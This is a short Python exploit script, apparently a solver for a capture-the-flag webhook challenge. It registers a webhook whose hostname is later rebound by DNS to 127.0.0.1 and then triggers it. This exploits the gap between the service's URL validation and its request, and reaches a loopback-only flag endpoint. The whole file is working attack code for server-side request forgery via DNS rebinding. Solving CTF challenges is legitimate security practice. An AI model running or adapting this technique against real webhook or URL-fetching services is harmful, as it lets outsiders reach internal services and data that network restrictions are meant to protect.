#!/usr/bin/env python3
"""DNS-rebinding solver for SunshineCTF 2025: Intergalactic Webhook Service."""

import argparse

import requests


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:31361", help="service base URL")
    parser.add_argument("--host", default="rebind.test", help="hostname served by the rebinding DNS server")
    args = parser.parse_args()

    target = args.url.rstrip("/")
    webhook_url = f"http://{args.host}:5001/flag"
    session = requests.Session()

    registered = session.post(f"{target}/register", data={"url": webhook_url})
    registered.raise_for_status()
    webhook_id = registered.json()["id"]
    print(f"[+] registered {webhook_id} for {webhook_url}")

    # The next lookup resolves the same name to 127.0.0.1.  The target performs
    # the validation and the POST in separate operations, so the POST reaches
    # its loopback-only flag service.
    triggered = session.post(f"{target}/trigger", data={"id": webhook_id})
    triggered.raise_for_status()
    result = triggered.json()
    print(f"[+] internal status: {result['status']}")
    print(f"[+] flag: {result['response']}")


if __name__ == "__main__":
    main()
